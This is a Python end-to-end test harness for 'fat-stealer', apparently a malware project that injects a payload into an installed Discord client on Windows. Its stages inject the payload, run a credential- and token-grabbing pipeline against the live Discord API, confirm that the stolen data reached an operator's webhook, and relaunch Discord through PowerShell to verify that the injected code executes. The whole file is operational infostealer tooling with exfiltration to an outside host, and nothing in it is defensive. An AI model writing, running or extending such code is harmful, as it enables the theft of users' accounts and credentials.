"""End-to-end test for fat-stealer on a real Windows machine.

Unlike the unit suite this test touches the real world: it injects into
the installed Discord, runs the full steal pipeline against the live
Discord API and the operator webhook, then relaunches Discord and
verifies the injected payload actually executes.

Run it with:

    python tests/e2e.py        (or: python main.py e2e)

Exit codes:
    0  every stage passed
    1  a stage failed
    2  skipped (not Windows, or no real webhook configured)
"""

from __future__ import annotations

import os
import platform
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

LAUNCH_TIMEOUT_SECONDS = 60
POLL_INTERVAL_SECONDS = 2


def _fail(stage: str, detail: str) -> int:
    print(f"[FAIL] {stage}: {detail}")
    return 1


def stage_inject() -> int:
    """Write the payload into the installed Discord and verify it landed."""
    from malware.inject import inject

    written = inject()
    if not written:
        return _fail("inject", "no Discord installation found")
    print(f"[OK] inject: payload written into {len(written)} file(s)")
    return 0


def stage_steal() -> int:
    """Run the full pipeline and require a 204 from the real webhook."""
    import malware

    responses: list[int] = []
    real_urlopen = urllib.request.urlopen

    def recording_urlopen(req, *args, **kwargs):
        resp = real_urlopen(req, *args, **kwargs)
        if getattr(req, "full_url", "").find("discord.com/api/webhooks") >= 0:
            responses.append(resp.status)
        return resp

    urllib.request.urlopen = recording_urlopen
    try:
        results = malware.grab_credentials()
    finally:
        urllib.request.urlopen = real_urlopen

    if "counts" not in results:
        return _fail("steal", "pipeline returned no counts")
    if not responses or min(responses) >= 300:
        return _fail("steal", f"webhook responses: {responses or 'none'}")

    print(f"[OK] steal: webhook answered {responses}, tokens={results['counts']['tokens']}")
    return 0


def _launch_discord() -> bool:
    """Start Discord outside the SSH session tree so it survives."""
    command = (
        "Invoke-CimMethod -ClassName Win32_Process -MethodName Create "
        '-Arguments @{CommandLine="' + _discord_exe() + '"} '
        "| Select-Object -ExpandProperty ReturnValue"
    )
    result = subprocess.run(
        ["powershell", "-NoProfile", "-Command", command],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    return result.stdout.strip() == "0"


def _discord_exe() -> str:
    local = os.getenv("LOCALAPPDATA", "")
    discord_dir = os.path.join(local, "Discord")
    fallback = os.path.join(discord_dir, "Discord.exe")
    try:
        versions = sorted(
            (
                os.path.join(discord_dir, name)
                for name in os.listdir(discord_dir)
                if name.startswith("app-")
            ),
            key=lambda p: tuple(int(x) for x in p.rsplit("app-", 1)[1].split(".")),
        )
    except (OSError, ValueError):
        return fallback
    return os.path.join(versions[-1], "Discord.exe") if versions else fallback


def stage_payload_runs() -> int:
    """Relaunch Discord and verify the injected payload executes."""
    marker = Path(os.getenv("TEMP", "")) / "fat-stealer-toplevel.txt"

    subprocess.run(
        ["taskkill", "/im", "Discord.exe", "/f"],
        capture_output=True,
        timeout=30,
        check=False,
    )
    marker.unlink(missing_ok=True)

    if not _launch_discord():
        return _fail("payload", "could not launch Discord")

    deadline = time.time() + LAUNCH_TIMEOUT_SECONDS
    while time.time() < deadline:
        if marker.is_file():
            print(f"[OK] payload: marker written ({marker.read_text().strip()})")
            return 0
        time.sleep(POLL_INTERVAL_SECONDS)

    return _fail("payload", f"no marker within {LAUNCH_TIMEOUT_SECONDS}s")


def main() -> int:
    if platform.system() != "Windows":
        print("[SKIP] e2e requires Windows with Discord installed")
        return 2

    from malware.config import load_config

    config = load_config()
    if not config.webhook_url or "TU_WEBHOOK" in config.webhook_url:
        print("[SKIP] set a real webhook_url in config.json to run the e2e")
        return 2

    stages = [stage_inject, stage_steal, stage_payload_runs]
    for stage in stages:
        code = stage()
        if code != 0:
            return code

    print("\nE2E PASS: injection, steal and payload all verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
